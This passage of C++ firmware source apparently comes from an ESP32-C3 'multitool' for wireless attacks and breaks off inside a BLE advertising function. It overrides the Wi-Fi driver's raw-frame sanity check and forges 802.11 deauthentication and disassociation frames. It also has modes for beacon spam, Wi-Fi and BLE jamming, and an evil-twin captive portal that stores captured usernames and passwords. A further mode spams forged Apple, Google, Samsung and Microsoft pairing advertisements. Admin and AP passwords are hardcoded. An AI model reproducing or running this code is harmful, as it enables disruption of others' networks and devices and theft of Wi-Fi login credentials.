#include "app.h"
#include "web_assets.h"

#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <Update.h>
#include <NimBLEDevice.h>
#include <NimBLEAdvertising.h>
#include <NimBLEAdvertisementData.h>
#include <NimBLEServer.h>
#include <esp_wifi.h>
#include <esp_mac.h>
#include <esp_netif.h>
#include <lwip/ip_addr.h>
#include <esp_random.h>
#include <vector>

// ---------------------------------------------------------------------------
// Configuration
// ---------------------------------------------------------------------------
#define FW_VERSION_STR   "1.2.0"
#define AP_SSID_DEFAULT  "C3-MultiTool"
#define AP_PASS_DEFAULT  "multitool123"
#define AP_PREFS_NS      "multitool"
#define AP_CHANNEL_DEF   1
#define ADMIN_USER       "admin"
#define ADMIN_PASS       "c3admin"
#define ADMIN_REALM      "MultiTool Admin"

#define MAX_SCAN         40
#define MAX_CREDS        20
#define MAX_DEAUTH_CLIENTS 16
#define SEEN_AP_MAX      48
#define SEEN_CLIENT_MAX  96
#define DEAUTH_ALL_DWELL_MS 220

static const IPAddress AP_IP(192, 168, 4, 1);
static const IPAddress AP_MASK(255, 255, 255, 0);
static const IPAddress AP_DHCP_START(192, 168, 4, 2);
static const IPAddress REPEATER_DEFAULT_DNS(1, 1, 1, 1);
static const uint8_t BCAST_MAC[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

static WebServer server(80);
static DNSServer dnsServer;

// ESP-IDF 5.5 validates raw 802.11 frames in esp_wifi_80211_tx() through a
// precompiled symbol. The build weakens it in libnet80211.a so this strong
// definition takes over and permits the deauth/beacon/jammer management frames.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  (void)arg;
  (void)arg2;
  (void)arg3;
  return 0;
}

// ---------------------------------------------------------------------------
// State
// ---------------------------------------------------------------------------
enum Mode : uint8_t {
  MODE_IDLE_AP = 0,
  MODE_DEAUTH,
  MODE_DEAUTH_ALL,
  MODE_BEACON,
  MODE_PORTAL,
  MODE_EVIL,
  MODE_BLE,
  MODE_REPEATER,
  MODE_JAMMER_WIFI,
  MODE_JAMMER_BLE
};

static Mode currentMode = MODE_IDLE_AP;
static uint32_t attackEndsAt = 0;
static uint32_t rebootAt = 0;

// Persistent control AP settings (NVS namespace AP_PREFS_NS)
static String controlApSsid = AP_SSID_DEFAULT;
static String controlApPass = AP_PASS_DEFAULT;
static bool currentApSecured = true;
static uint32_t apRefreshAt = 0;

struct ApInfo {
  String ssid;
  uint8_t bssid[6];
  int8_t rssi;
  uint8_t channel;
  uint8_t enc;
};
static ApInfo scanResults[MAX_SCAN];
static int scanCount = 0;
static bool scanDone = false;
static bool scanInProgress = false;

enum PendingType : uint8_t {
  ACT_NONE = 0, ACT_SCAN, ACT_DEAUTH, ACT_DEAUTH_ALL, ACT_BEACON,
  ACT_BLE, ACT_PORTAL, ACT_EVIL, ACT_STOP, ACT_WIFI, ACT_UNLINK, ACT_REBOOT,
  ACT_REPEATER, ACT_JAMMER
};
enum JammerKind : uint8_t {
  JAMMER_KIND_WIFI = 1,
  JAMMER_KIND_BLE = 2
};
struct PendingAction {
  PendingType type = ACT_NONE;
  uint32_t due = 0;
  int a = 0, b = 0, c = 0, d = 1;
  String s1, s2, s3, s4, s5;
};
static PendingAction pending;

// Deauth
static uint8_t targetBssid[6];
static uint8_t targetChannel = 1;
static uint32_t deauthFrames = 0;
static uint32_t lastDeauthAt = 0;
static int deauthClientsSeen = 0;

static uint8_t daChannel = 1;
static uint32_t daPhaseStart = 0;

// Beacon spam
static std::vector<String> beaconSsids;
static uint32_t beaconsSent = 0;
static uint32_t lastBeaconAt = 0;

// Portal / evil twin
static String portalSsid;
static uint8_t evilBssid[6];
static bool evilDeauthEnabled = false;
static uint32_t evilDeauthFrames = 0;
static uint32_t lastEvilDeauthAt = 0;

struct Cred {
  String time;
  String ssid;
  String user;
  String pass;
  String ip;
};
static Cred creds[MAX_CREDS];
static int credCount = 0;

// Sniffer rings
struct SeenAp { uint8_t bssid[6]; uint8_t channel; };
struct SeenClient { uint8_t client[6]; uint8_t bssid[6]; uint8_t channel; };
static SeenAp seenAps[SEEN_AP_MAX];
static volatile uint16_t seenApHead = 0;
static volatile uint16_t seenApCount = 0;
static SeenClient seenClients[SEEN_CLIENT_MAX];
static volatile uint16_t seenClientHead = 0;
static volatile uint16_t seenClientCount = 0;
static portMUX_TYPE sniffMux = portMUX_INITIALIZER_UNLOCKED;

// BLE spam / BLE jammer share a persistent NimBLE session per active run.
static bool bleActive = false;
static bool bleJammerActive = false;
static bool bleStackInited = false;
static bool bleAdvActive = false;
static uint8_t blePresetMode = 0;
static uint32_t bleBursts = 0;
static uint32_t bleNextBurstAt = 0;
static uint32_t bleBurstEndsAt = 0;
static uint32_t bleCycle = 0;
static String bleError;
static NimBLEAdvertising *bleAdv = nullptr;
static NimBLEServer *bleServer = nullptr;

// Wi-Fi / BLE jammer
static uint8_t jammerChannel = 1;
static uint32_t jammerFrames = 0;
static uint32_t jammerBursts = 0;
static uint32_t lastJammerAt = 0;
static String jammerError;

// STA link
static bool staConnecting = false;
static uint32_t staConnectStart = 0;
static String staTargetSsid;

// Repeater (AP+STA with NAPT)
static bool repeaterNapt = false;
static String repeaterUpSsid;
static String repeaterApSsid;
static String repeaterError;
static IPAddress repeaterDhcpDns(0, 0, 0, 0);
static uint32_t repeaterNextNaptTry = 0;

// OTA upload state
static bool updateRejected = false;
static bool updateSuccess = false;
static String updateError;

// Serial CLI
static String serialBuf;

// ---------------------------------------------------------------------------
// Prototypes for functions used before their definitions
// ---------------------------------------------------------------------------
static void startIdleAP();
static void stopBleSpam();
static void runScan();
static void servePortal(bool showError);
static void serveWebUI();
static bool requireAdmin();
static void handleNotFound();
static void handleProbe();
static void handlePortalCapture();
static void sendJson(int code, const String &body);
static void sendError(int code, const String &msg);

// ---------------------------------------------------------------------------
// Small helpers
// ---------------------------------------------------------------------------
static bool isPortalMode() {
  return currentMode == MODE_PORTAL || currentMode == MODE_EVIL;
}

static const char *modeToStr(Mode m) {
  switch (m) {
    case MODE_IDLE_AP:    return "IDLE_AP";
    case MODE_DEAUTH:     return "DEAUTH";
    case MODE_DEAUTH_ALL: return "DEAUTH_ALL";
    case MODE_BEACON:     return "BEACON";
    case MODE_PORTAL:     return "PORTAL";
    case MODE_EVIL:       return "EVIL_TWIN";
    case MODE_BLE:        return "BLE_SPAM";
    case MODE_REPEATER:   return "REPEATER";
    case MODE_JAMMER_WIFI:return "JAMMER_WIFI";
    case MODE_JAMMER_BLE: return "JAMMER_BLE";
  }
  return "UNKNOWN";
}

static void macToStr(const uint8_t *mac, char out[18]) {
  snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X",
           mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

static bool parseMac(const String &s, uint8_t out[6]) {
  if (s.length() != 17) return false;
  unsigned int b[6];
  char sep[5];
  if (sscanf(s.c_str(), "%2x%c%2x%c%2x%c%2x%c%2x%c%2x",
             &b[0], &sep[0], &b[1], &sep[1], &b[2], &sep[2],
             &b[3], &sep[3], &b[4], &sep[4], &b[5]) != 11) return false;
  for (int i = 0; i < 5; i++) {
    if (sep[i] != ':') return false;
  }
  for (int i = 0; i < 6; i++) {
    if (b[i] > 0xFF) return false;
    out[i] = (uint8_t)b[i];
  }
  return true;
}

static bool isHex64(const String &s) {
  if (s.length() != 64) return false;
  for (size_t i = 0; i < 64; i++) {
    char c = s[i];
    if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F'))) return false;
  }
  return true;
}

static String jsonEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    uint8_t c = (uint8_t)in[i];
    switch (c) {
      case '"':  out += "\\\""; break;
      case '\\': out += "\\\\"; break;
      case '\n': out += "\\n"; break;
      case '\r': out += "\\r"; break;
      case '\t': out += "\\t"; break;
      default:
        if (c < 0x20) {
          char buf[7];
          snprintf(buf, sizeof(buf), "\\u%04x", c);
          out += buf;
        } else {
          out += (char)c;
        }
        break;
    }
  }
  return out;
}

static String htmlEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    switch (c) {
      case '&': out += "&amp;"; break;
      case '<': out += "&lt;"; break;
      case '>': out += "&gt;"; break;
      case '"': out += "&quot;"; break;
      case '\'': out += "&#39;"; break;
      default: out += c; break;
    }
  }
  return out;
}

static const char *encToStr(uint8_t e) {
  switch ((wifi_auth_mode_t)e) {
    case WIFI_AUTH_OPEN:            return "OPEN";
    case WIFI_AUTH_WEP:             return "WEP";
    case WIFI_AUTH_WPA_PSK:         return "WPA";
    case WIFI_AUTH_WPA2_PSK:        return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/2";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-ENT";
    case WIFI_AUTH_WPA3_PSK:        return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/3";
    case WIFI_AUTH_WAPI_PSK:        return "WAPI";
    case WIFI_AUTH_OWE:             return "OWE";
    default:                        return "UNK";
  }
}

static const char *blePresetName(uint8_t p) {
  switch (p) {
    case 1: return "apple";
    case 2: return "google";
    case 3: return "samsung";
    case 4: return "microsoft";
    case 5: return "flipper";
    default: return "all";
  }
}

static uint8_t blePresetFromStr(const String &s) {
  if (s == "apple") return 1;
  if (s == "google") return 2;
  if (s == "samsung") return 3;
  if (s == "microsoft") return 4;
  if (s == "flipper") return 5;
  return 0;
}

static void setAttackEnd(int seconds) {
  if (seconds > 0) {
    if (seconds > 3600) seconds = 3600;
    attackEndsAt = millis() + (uint32_t)seconds * 1000UL;
  } else {
    attackEndsAt = 0;
  }
}

static void makeRandomBssid(uint8_t bssid[6]) {
  esp_fill_random(bssid, 6);
  bssid[0] = (bssid[0] & 0xFC) | 0x02; // locally administered, unicast
}

// ---------------------------------------------------------------------------
// Persistent control AP settings
// ---------------------------------------------------------------------------
static bool validApSsid(const String &s) {
  return s.length() >= 1 && s.length() <= 32;
}

static bool validApPass(const String &s) {
  return s.length() == 0 || (s.length() >= 8 && s.length() <= 63);
}

static void loadApSettings() {
  controlApSsid = AP_SSID_DEFAULT;
  controlApPass = AP_PASS_DEFAULT;
  Preferences prefs;
  if (prefs.begin(AP_PREFS_NS, true)) {
    if (prefs.isKey("ap_ssid")) {
      String ssid = prefs.getString("ap_ssid", "");
      if (validApSsid(ssid)) controlApSsid = ssid;
    }
    if (prefs.getBool("ap_open", false)) {
      controlApPass = "";
    } else if (prefs.isKey("ap_pass")) {
      String pass = prefs.getString("ap_pass", "");
      if (pass.length() >= 8 && pass.length() <= 63) controlApPass = pass;
    }
    prefs.end();
  }
  currentApSecured = controlApPass.length() > 0;
  Serial.printf("[ap] control settings: ssid='%s' (%s)\n",
                controlApSsid.c_str(), currentApSecured ? "WPA2" : "OPEN");
}

static bool saveApSettings(const String &ssid, const String &pass) {
  Preferences prefs;
  if (!prefs.begin(AP_PREFS_NS, false)) {
    Serial.println(F("[ap] failed to open preferences"));
    return false;
  }
  bool open = pass.length() == 0;
  size_t ssidWritten = prefs.putString("ap_ssid", ssid);
  size_t openWritten = prefs.putBool("ap_open", open);
  size_t passWritten = 0;
  if (!open) passWritten = prefs.putString("ap_pass", pass);
  prefs.end();
  bool ok = (ssidWritten == ssid.length()) &&
            (openWritten == 1) &&
            (open || passWritten == pass.length());
  Serial.printf("[ap] save settings %s\n", ok ? "ok" : "failed");
  return ok;
}

// Bring the control softAP up with the persisted SSID/password. APClass::create()
// only rewrites the Wi-Fi AP config when credentials/channel actually change, so
// this also works for credential refresh while the AP is already running.
static bool configureControlAp(uint8_t ch) {
  if (ch < 1 || ch > 13) ch = 1;
  bool secured = controlApPass.length() >= 8;
  const char *passPtr = secured ? controlApPass.c_str() : nullptr;
  wifi_auth_mode_t auth = secured ? WIFI_AUTH_WPA2_PSK : WIFI_AUTH_OPEN;
  bool ok = WiFi.softAP(controlApSsid.c_str(), passPtr, ch, 0, 4, false, auth);
  if (ok) currentApSecured = secured;
  return ok;
}

static uint8_t controlApConfigChannel() {
  wifi_config_t conf;
  if (esp_wifi_get_config(WIFI_IF_AP, &conf) == ESP_OK &&
      conf.ap.channel >= 1 && conf.ap.channel <= 13) {
    return conf.ap.channel;
  }
  int ch = WiFi.channel();
  return (ch >= 1 && ch <= 13) ? (uint8_t)ch : (uint8_t)AP_CHANNEL_DEF;
}

static void refreshControlAp() {
  if (isPortalMode() || currentMode == MODE_REPEATER) return;
  // Keep the AP's configured channel field so APClass::create() only changes
  // credentials (in AP+STA mode the actual channel follows the STA anyway).
  uint8_t ch = controlApConfigChannel();
  if (configureControlAp(ch)) {
    Serial.printf("[ap] control AP refreshed: ssid='%s' (%s) ch=%d\n",
                  controlApSsid.c_str(), currentApSecured ? "WPA2" : "OPEN", (int)ch);
  } else {
    Serial.println(F("[ap] control AP refresh failed"));
  }
}

// ---------------------------------------------------------------------------
// Sniffer callback + collectors
// ---------------------------------------------------------------------------
static void snifferCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  (void)type;
  if (!buf) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  uint16_t len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  const uint8_t *p = pkt->payload;
  uint8_t fc0 = p[0];
  if ((fc0 & 0x03) != 0) return;
  uint8_t ftype = (fc0 >> 2) & 0x03;
  uint8_t subtype = (fc0 >> 4) & 0x0F;
  uint8_t ch = pkt->rx_ctrl.channel;
  if (ch == 0 || ch > 14) ch = 1;

  if (ftype == 0 && (subtype == 8 || subtype == 5)) {
    // Beacon or probe response: addr3 is the BSSID
    portENTER_CRITICAL(&sniffMux);
    uint16_t idx = seenApHead % SEEN_AP_MAX;
    memcpy(seenAps[idx].bssid, p + 16, 6);
    seenAps[idx].channel = ch;
    seenApHead = (uint16_t)((seenApHead + 1) % SEEN_AP_MAX);
    if (seenApCount < SEEN_AP_MAX) seenApCount++;
    portEXIT_CRITICAL(&sniffMux);
    return;
  }

  if (ftype == 2) {
    uint8_t fc1 = p[1];
    bool tods = (fc1 & 0x01) != 0;
    bool fromds = (fc1 & 0x02) != 0;
    const uint8_t *client = nullptr;
    const uint8_t *bssid = nullptr;
    if (tods && !fromds) {
      bssid = p + 4;
      client = p + 10;
    } else if (!tods && fromds) {
      bssid = p + 10;
      client = p + 4;
    } else {
      return;
    }
    if (client[0] & 0x01) return;          // multicast / broadcast client
    if (bssid[0] & 0x01) return;           // not a valid AP BSSID
    if (memcmp(client, bssid, 6) == 0) return;
    portENTER_CRITICAL(&sniffMux);
    uint16_t idx = seenClientHead % SEEN_CLIENT_MAX;
    memcpy(seenClients[idx].client, client, 6);
    memcpy(seenClients[idx].bssid, bssid, 6);
    seenClients[idx].channel = ch;
    seenClientHead = (uint16_t)((seenClientHead + 1) % SEEN_CLIENT_MAX);
    if (seenClientCount < SEEN_CLIENT_MAX) seenClientCount++;
    portEXIT_CRITICAL(&sniffMux);
  }
}

static int collectClientsForBssid(const uint8_t bssid[6], uint8_t out[][6], int maxOut) {
  int n = 0;
  uint16_t count = seenClientCount;
  if (count > SEEN_CLIENT_MAX) count = SEEN_CLIENT_MAX;
  portENTER_CRITICAL(&sniffMux);
  uint16_t head = seenClientHead % SEEN_CLIENT_MAX;
  for (uint16_t i = 0; i < count && n < maxOut; i++) {
    uint16_t pos = (uint16_t)((head + SEEN_CLIENT_MAX - 1 - i) % SEEN_CLIENT_MAX);
    const SeenClient &c = seenClients[pos];
    if (c.channel > 14) continue;
    if (memcmp(c.bssid, bssid, 6) != 0) continue;
    bool dup = false;
    for (int j = 0; j < n; j++) {
      if (memcmp(out[j], c.client, 6) == 0) { dup = true; break; }
    }
    if (!dup) memcpy(out[n++], c.client, 6);
  }
  portEXIT_CRITICAL(&sniffMux);
  return n;
}

// ---------------------------------------------------------------------------
// Wi-Fi base modes
// ---------------------------------------------------------------------------
static void stopBleSpam() {
  if (bleAdv) {
    bleAdv->stop();
    bleAdv = nullptr;
  }
  if (bleStackInited) {
    // clearAll=true deletes the server/advertising objects so repeated runs do
    // not leak or reuse stale NimBLE objects.
    NimBLEDevice::deinit(true);
    bleStackInited = false;
  }
  bleAdv = nullptr;
  bleServer = nullptr;
  bleAdvActive = false;
  bleNextBurstAt = 0;
  bleBurstEndsAt = 0;
  bool wasBle = bleActive || bleJammerActive ||
                currentMode == MODE_BLE || currentMode == MODE_JAMMER_BLE;
  bleActive = false;
  bleJammerActive = false;
  if (currentMode == MODE_BLE || currentMode == MODE_JAMMER_BLE) {
    currentMode = MODE_IDLE_AP;
    attackEndsAt = 0;
  }
  if (wasBle) Serial.println(F("[ble] radio stopped"));
}

// Normal TX power. Max power (20 dBm) can brown out small boards like the
// C3 Super Mini and make the AP disappear, so stay at a normal level.
static void applyMaxTxPower() {
  WiFi.setTxPower(WIFI_POWER_15dBm);
}

static void disableNapt() {
  if (!repeaterNapt) return;
  WiFi.AP.enableNAPT(false);
  repeaterNapt = false;
}

// Configure the DNS server advertised by the softAP DHCP server. ESP-IDF
// requires the DHCP server to be stopped while changing the option mask, so
// stop it, update the option/DNS and start it again. With enable=false the
// default behaviour is restored (DNS offer off, AP IP used as fallback via
// CONFIG_LWIP_DHCPS_ADD_DNS). esp_netif_set_dns_info rejects 0.0.0.0, so the
// server address is only set when enabling.
static bool setApDhcpDns(bool enable, IPAddress dns) {
  esp_netif_t *apNetif = WiFi.AP.netif();
  if (!apNetif) return false;
  esp_err_t err = esp_netif_dhcps_stop(apNetif);
  if (err && err != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED) {
    Serial.printf("[dhcp] DHCPS stop failed: %s\n", esp_err_to_name(err));
    return false;
  }
  uint8_t offer = enable ? 0x02 : 0x00;  // OFFER_DNS
  err = esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_SET, ESP_NETIF_DOMAIN_NAME_SERVER,
                               &offer, sizeof(offer));
  if (err == ESP_OK && enable) {
    esp_netif_dns_info_t d = {};
    d.ip.type = IPADDR_TYPE_V4;
    d.ip.u_addr.ip4.addr = static_cast<uint32_t>(dns);
    err = esp_netif_set_dns_info(apNetif, ESP_NETIF_DNS_MAIN, &d);
  }
  esp_err_t startErr = esp_netif_dhcps_start(apNetif);
  if (startErr && startErr != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STARTED) err = startErr;
  if (err) Serial.printf("[dhcp] AP DNS option failed: %s\n", esp_err_to_name(err));
  return err == ESP_OK;
}

// Start the control AP. softAPConfig() must run before softAP() so the
// static IP/DHCP settings are in place when the AP interface comes up, and
// the softAP() result is checked instead of failing silently
// (which left the board running with no visible SSID).
static bool startControlAP(uint8_t channel) {
  WiFi.setSleep(false);
  WiFi.mode(WIFI_AP);
  delay(50);
  if (!WiFi.softAPConfig(AP_IP, AP_IP, AP_MASK)) {
    Serial.println(F("[ap] softAPConfig failed"));
  }
  bool ok = configureControlAp(channel);
  Serial.printf("[ap] softAP: %s ssid='%s' (%s) ip=%s ch=%u\n",
                ok ? "ok" : "FAILED", WiFi.softAPSSID().c_str(),
                currentApSecured ? "WPA2" : "OPEN",
                WiFi.softAPIP().toString().c_str(), (unsigned)channel);
  applyMaxTxPower();
  return ok;
}


// Watchdog for the control AP: verify it is really up (mode, SSID, IP) and
// restart it if any check fails. Runs only in idle AP mode so it never
// interferes with other modes, with a cooldown between restarts.
static void checkControlAP() {
  if (currentMode != MODE_IDLE_AP) return;
  if (apRefreshAt != 0) return;  // credential refresh in progress
  static uint32_t lastCheck = 0;
  static uint32_t lastRestart = 0;
  uint32_t now = millis();
  if (now - lastCheck < 3000) return;
  lastCheck = now;
  bool modeOk = (WiFi.getMode() & WIFI_MODE_AP) != 0;
  bool ssidOk = WiFi.softAPSSID() == controlApSsid;
  bool ipOk = WiFi.softAPIP() != IPAddress(0, 0, 0, 0);
  if (modeOk && ssidOk && ipOk) return;
  Serial.printf("[ap] health check FAILED mode=%d ssid='%s' ip=%s expected='%s'\n",
                (int)WiFi.getMode(), WiFi.softAPSSID().c_str(),
                WiFi.softAPIP().toString().c_str(), controlApSsid.c_str());
  if (now - lastRestart < 10000) return;
  lastRestart = now;
  Serial.println(F("[ap] restarting control AP"));
  WiFi.softAPdisconnect(false);
  delay(100);
  startControlAP(AP_CHANNEL_DEF);
}

static void startIdleAP() {
  stopBleSpam();
  disableNapt();
  dnsServer.stop();
  esp_wifi_set_promiscuous(false);
  deauthClientsSeen = 0;
  evilDeauthEnabled = false;
  portalSsid = "";
  repeaterUpSsid = "";
  repeaterApSsid = "";
  repeaterError = "";
  bool hadRepeaterDns = (repeaterDhcpDns != IPAddress(0, 0, 0, 0));
  staConnecting = false;
  if (WiFi.getMode() & WIFI_MODE_STA) {
    WiFi.disconnect(false, false);
    delay(20);
  }
  startControlAP(AP_CHANNEL_DEF);
  if (hadRepeaterDns) setApDhcpDns(false, IPAddress(0, 0, 0, 0));
  repeaterDhcpDns = IPAddress(0, 0, 0, 0);
  jammerChannel = 1;
  jammerFrames = 0;
  jammerBursts = 0;
  lastJammerAt = 0;
  jammerError = "";
  applyMaxTxPower();
  currentMode = MODE_IDLE_AP;
  attackEndsAt = 0;
}

static void enterAttackBase(uint8_t ch) {
  stopBleSpam();
  dnsServer.stop();
  esp_wifi_set_promiscuous(false);
  if (ch < 1 || ch > 13) ch = 1;
  WiFi.setSleep(false);
  WiFi.mode(WIFI_AP);
  // Keep the control AP's SSID/password on the target channel so the web UI
  // can be reached again while a single-channel attack is running.
  configureControlAp(ch);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  WiFi.softAPConfig(AP_IP, AP_IP, AP_MASK);
  applyMaxTxPower();
  portENTER_CRITICAL(&sniffMux);
  seenApHead = 0; seenApCount = 0;
  seenClientHead = 0; seenClientCount = 0;
  portEXIT_CRITICAL(&sniffMux);
  wifi_promiscuous_filter_t filter = {};
  filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(snifferCb);
  esp_wifi_set_promiscuous(true);
  delay(30);
}

static bool txDeauth(const uint8_t dest[6], const uint8_t src[6], const uint8_t bssid[6], uint8_t reason) {
  uint8_t frame[26];
  frame[0] = 0xC0; // deauth
  frame[1] = 0x00;
  frame[2] = 0x00;
  frame[3] = 0x00;
  memcpy(frame + 4, dest, 6);
  memcpy(frame + 10, src, 6);
  memcpy(frame + 16, bssid, 6);
  frame[22] = 0xF0;
  frame[23] = 0xFF;
  frame[24] = reason;
  frame[25] = 0x00;
  return esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false) == ESP_OK;
}

static bool txDisassoc(const uint8_t dest[6], const uint8_t src[6], const uint8_t bssid[6], uint8_t reason) {
  uint8_t frame[26];
  frame[0] = 0xA0; // disassociation
  frame[1] = 0x00;
  frame[2] = 0x00;
  frame[3] = 0x00;
  memcpy(frame + 4, dest, 6);
  memcpy(frame + 10, src, 6);
  memcpy(frame + 16, bssid, 6);
  frame[22] = 0xF0;
  frame[23] = 0xFF;
  frame[24] = reason;
  frame[25] = 0x00;
  return esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false) == ESP_OK;
}

// ---------------------------------------------------------------------------
// BLE spam (NimBLE-Arduino 2.x)
// ---------------------------------------------------------------------------
static void makeBleName(char *out, size_t len) {
  static const char alpha[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
  for (size_t i = 0; i < len; i++) out[i] = alpha[esp_random() % (sizeof(alpha) - 1)];
  out[len] = '\0';
}

static void buildBleAdvData(uint8_t type, NimBLEAdvertisementData &adv) {
  if (type == 1) { // Apple proximity / action
    if ((esp_random() % 10) != 0) {
      uint8_t buf[21];
      buf[0] = 0x14; buf[1] = 0xFF; buf[2] = 0x4C; buf[3] = 0x00;
      buf[4] = 0x07; buf[5] = 0x0F; buf[6] = 0x00;
      static const uint16_t models[] = {
        0x0220, 0x0F20, 0x1320, 0x1420, 0x0E20, 0x0A20, 0x0055, 0x0C20,
        0x1120, 0x0520, 0x1020, 0x0920, 0x1720, 0x1220, 0x1620
      };
      uint16_t m = models[esp_random() % (sizeof(models) / sizeof(models[0]))];
      buf[7] = (uint8_t)((m >> 8) & 0xFF);
      buf[8] = (uint8_t)(m & 0xFF);
      static const uint8_t fixed[] = {0xAC, 0x90, 0x85, 0x75, 0x94, 0x65};
      memcpy(buf + 9, fixed, 6);
      esp_fill_random(buf + 15, 5);
      buf[20] = 0x00;
      adv.addData(buf, sizeof(buf));
    } else {
      uint8_t buf[11] = {0x0A, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0xC0, 0x00, 0x00, 0x00, 0x00};
      static const uint8_t actions[] = {0x27, 0x09, 0x02, 0x1E, 0x2B, 0x2F, 0x01, 0x06, 0x20};
      buf[7] = actions[esp_random() % (sizeof(actions) / sizeof(actions[0]))];
      esp_fill_random(buf + 8, 3);
      adv.addData(buf, sizeof(buf));
    }
  } else if (type == 2) { // Google Fast Pair
    int8_t tx = (int8_t)((int)(esp_random() % 121) - 100);
    uint8_t buf[14] = {
      3, 0x03, 0x2C, 0xFE,
      6, 0x16, 0x2C, 0xFE, 0x00, 0xB7, 0x27,
      2, 0x0A, (uint8_t)tx
    };
    adv.addData(buf, sizeof(buf));
  } else if (type == 3) { // Samsung watch
    static const uint8_t models[] = {
      0x1A, 0x02, 0x03, 0x06, 0x07, 0x08, 0x09, 0x0B, 0x0C, 0x11,
      0x12, 0x14, 0x16, 0x17, 0x1C, 0x1D, 0x20
    };
    uint8_t buf[15] = {
      14, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00,
      0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, 0x00
    };
    buf[14] = models[esp_random() % (sizeof(models) / sizeof(models[0]))];
    adv.addData(buf, sizeof(buf));
  } else if (type == 4) { // Microsoft Swift Pair
    char name[6];
    makeBleName(name, 5);
    uint8_t buf[24];
    size_t i = 0;
    buf[i++] = (uint8_t)(6 + 5); // length: type(1) + company(2) + 3 bytes + name(5)
    buf[i++] = 0xFF;
    buf[i++] = 0x06;
    buf[i++] = 0x00;
    buf[i++] = 0x03;
    buf[i++] = 0x00;
    buf[i++] = 0x80;
    memcpy(buf + i, name, 5);
    i += 5;
    adv.addData(buf, i);
  } else { // Flipper-style
    char name[6];
    makeBleName(name, 5);
    uint8_t buf[32];
    size_t i = 0;
    buf[i++] = 0x02; buf[i++] = 0x01; buf[i++] = 0x06;
    buf[i++] = 0x06; buf[i++] = 0x09;
    memcpy(buf + i, name, 5); i += 5;
    buf[i++] = 0x03; buf[i++] = 0x02;
    buf[i++] = (uint8_t)(0x80 + (esp_random() % 3) + 1);
    buf[i++] = 0x30;
    buf[i++] = 0x02; buf[i++] = 0x0A; buf[i++] = 0x00;
    buf[i++] = 0x09; buf[i++] = 0xFF; buf[i++] = 0xBA; buf[i++] = 0x0F;
    buf[i++] = 0x4C; buf[i++] = 0x75; buf[i++] = 0x67; buf[i++] = 0x26; buf[i++] = 0xE1; buf[i++] = 0x80;
    adv.addData(buf, i);
  }
}

static void buildBleJammerData(NimBLEAdvertisementData &adv) {
  // 31-byte legacy advertising payload (maximum): random manufacturer data.
  uint8_t buf[31];
  buf[0] = 30;
  buf[1] = 0xFF;
  esp_fill_random(buf + 2, sizeof(buf) - 2);
  adv.addData(buf, sizeof(buf));
}

static void makeBleRandomAddress(uint8_t out[6]) {
  for (;;) {
    esp_fill_random(out, 6);
    // Top two bits 11 mark a static random address; the remaining 46-bit
    // random part must not be all zeros or all ones (NimBLE rejects popcount
    // 0 or 46).
    out[5] = (uint8_t)((out[5] & 0x3F) | 0xC0);
    int ones = 0;
    for (int i = 0; i < 5; i++) ones += __builtin_popcount(out[i]);
    ones += __builtin_popcount(out[5] & 0x3F);
    if (ones != 0 && ones != 46) return;
  }
}

// Keep one NimBLE session alive for the whole spam/jammer run. Re-initialising
// the controller and creating objects on every burst caused the old code to
// miss bursts, block for 150 ms, and leak/stale server objects.
static bool ensureBleSession() {
  if (bleStackInited) return true;
  if (!NimBLEDevice::init("")) {
    bleError = "NimBLE init failed";
    return false;
  }
  bleStackInited = true;
  NimBLEDevice::setPower(20);
  bleServer = NimBLEDevice::createServer();
  if (!bleServer) {
    bleError = "BLE server failed";
    NimBLEDevice::deinit(true);
    bleStackInited = false;
    bleAdv = nullptr;
    bleServer = nullptr;
    return false;
  }
  bleAdv = bleServer->getAdvertising();
  if (!bleAdv) {
    bleError = "BLE advertising failed";
    NimBLEDevice::deinit(true);
    bleStackInited = false;
    bleAdv = nullptr;
    bleServer = nullptr;
    return false;
  }
  // Non-connectable, non-scannable advertising (ADV_NONCONN_IND).
  bleAdv->setConnectableMode(BLE_GAP_CONN_MODE_NON);
  bleAdv->setDiscoverableMode(BLE_GAP_DISC_MODE_NON);
  bleAdv->enableScanResponse(false);
  return true;
}

static bool bleStartAdv(bool jammer, uint8_t type) {
  if (!ensureBleSession()) return false;
  if (!bleAdv) {
    bleError = "BLE advertising unavailable";
    return false;
  }
  if (bleAdvActive) {
    bleAdv->stop();
    bleAdvActive = false;
  }
  uint8_t advAddr[6];
  makeBleRandomAddress(advAddr);
  if (!NimBLEDevice::setOwnAddr(advAddr)) {
    bleError = "BLE address failed";
    return false;
  }
  if (!NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM)) {
    bleError = "BLE address type failed";
    return false;
  }
